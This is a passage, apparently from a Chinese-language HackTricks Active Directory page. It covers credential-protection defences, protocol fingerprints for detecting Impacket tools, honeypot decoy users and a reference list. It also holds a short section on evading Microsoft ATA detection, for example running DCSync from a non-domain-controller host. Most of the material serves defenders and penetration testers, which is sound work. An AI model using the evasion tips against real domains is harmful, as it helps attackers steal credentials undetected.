https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>一些通用防御措施

[**在此了解有关如何保护凭据的更多信息。**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**凭据保护防御措施**

- **域管理员限制**：建议仅允许域管理员登录域控制器，避免在其他主机上使用其账户。
- **服务账户权限**：服务不应以域管理员（DA）权限运行，以确保安全。
- **权限的时间限制**：对于需要 DA 权限的任务，应限制权限的使用时长。可通过以下方式实现：`Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **LDAP 中继缓解**：审计事件 ID 2889/3074/3075，然后在 DC/客户端上强制启用 LDAP 签名和 LDAPS 通道绑定，以阻止 LDAP 中间人/中继攻击。

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Impacket 活动的协议级指纹识别

若要检测常见的 AD 攻击手法，**不要只依赖由操作者控制的痕迹**，例如重命名后的二进制文件、服务名称、临时批处理文件或输出路径。先建立基准，了解合法 Windows 客户端如何构造 [Kerberos](kerberos-authentication.md)、[NTLM](../ntlm/README.md)、SMB、LDAP、DCE/RPC 和 WMI 流量，然后查找即使操作者编辑了 `psexec.py` 后仍然存在的**实现特征**， `wmiexec.py`、`dcomexec.py`、`atexec.py` 或 `ntlmrelayx.py`。<sup>[[8]](#references)</sup>

- **高置信度的独立候选特征**（与自己的基准验证后）：
  - 使用 `auth_context_id = 79231 + ctx_id` 进行 DCE/RPC 身份验证
  - DCE/RPC 身份验证填充内容为 `0xff`
  - LDAP Kerberos 绑定会将原始 Kerberos `AP-REQ` 直接放入 SPNEGO `mechToken`
  - SMB2/3 协商请求中的 `ClientGuid` 值看起来像 ASCII 字符串
  - WMI `IWbemLevel1Login::NTLMLogin` 使用非标准命名空间 `//./root/cimv2`
  - 硬编码的 Kerberos nonce 值
- **更适合作为关联分析/评分特征**：
  - 稀疏或重复的 Kerberos etype 列表、异常或缺失的 `PA-DATA`，或与原生 Windows 不同的 TGS-REQ etype 顺序
  - 缺少版本信息的 NTLM Type 1 消息，或主机名为空的 Type 3 消息
  - 在 DCE/RPC 中承载的原始 NTLMSSP（而非 SPNEGO）、缺少 DCE/RPC 验证尾部，或 SPNEGO/Kerberos OID 不匹配
  - 同一主机/用户/会话/时间窗口内出现多项此类特征，远比任何单一的弱特征更有说服力
- **用作补充信息，而非独立告警**：
  - 默认文件名、输出路径、随机服务名称、临时批处理文件名、默认计算机帐户名，以及工具特有的 HTTP/WebDAV/RDP/MSSQL 字符串
  - 这些内容很容易被操作者更改，最适合用于解释为何跨协议聚类值得怀疑
- **运行说明**：
  - 其中某些信号需要解密流量、[PCAP/Zeek 解析](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md)、ETW 或服务端可见性
  - 将其提升为告警前，先针对 Samba/Linux 客户端、设备和旧版软件进行验证
  - 随着对基线的信心增强，将检测逐步从补充信息提升至狩猎，再提升至告警

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**实施欺骗技术**

- 实施欺骗技术包括设置陷阱，例如诱饵用户或计算机，并赋予其密码永不过期或标记为“信任此用户进行委派”等特征。详细做法包括创建具有特定权限的用户，或将其添加到高权限组。<sup>[[2]](#references)</sup>
- 一个实用示例是使用以下工具：`Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- 有关部署欺骗技术的更多信息，请参阅 [GitHub 上的 Deploy-Deception](https://github.com/samratashok/Deploy-Deception)。

### <span class="translation-source-anchor" id="identifying-deception"></span>**识别欺骗**

- **对于用户对象**：可疑指标包括异常的 ObjectSID、较少的登录次数、创建日期以及较低的错误密码计数。
- **一般指标**：将潜在诱饵对象的属性与真实对象的属性进行比较，可以发现不一致之处。[HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) 等工具可协助识别此类欺骗。

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**绕过检测系统**

- **绕过 Microsoft ATA 检测**：
  - **用户枚举**：避免在域控制器上枚举会话，以防触发 ATA 检测。
  - **票据冒充**：使用 **aes** 密钥创建票据，有助于避免降级至 NTLM，从而规避检测。
  - **DCSync 攻击**：建议从非域控制器执行，以避免 ATA 检测；直接在域控制器上执行会触发告警。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [域信任攻击指南](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [伪造信任关系以实施 Active Directory 欺骗](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [从域管理员到企业管理员](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF Collection – 用于 Active Directory 攻击的内存 LDAP 工具包](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! 将 NTLM 哈希武器化为字典](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF（NetExec AD 实验室）– 海盗](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – 剖析 Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon：通过 Netlogon 接管 Active Directory 帐户](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - 如何管理与 CVE-2020-1472 相关的 Netlogon 安全通道连接变更](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [探索被遗忘的 Null Session 和 MS-RPC 接口](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [SID 筛选器能否作为域之间的安全边界？（第 4 部分）- 绕过 SID 筛选的研究](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [SID 筛选器能否作为域之间的安全边界？（第 5 部分）- Golden GMSA 信任攻击：从子域到父域](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [SID 筛选器能否作为域之间的安全边界？（第 6 部分）- 架构更改信任攻击：从子域到父域](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [借助 ESC5 从 DA 升级到 EA](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [滥用 AD CS，在 5 分钟内从子域管理员提升为企业管理员：后续篇](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [袖中王牌：设计 Active Directory DACL 后门](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [NetExec pre2k 模块源码](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership 属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB 海盗](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
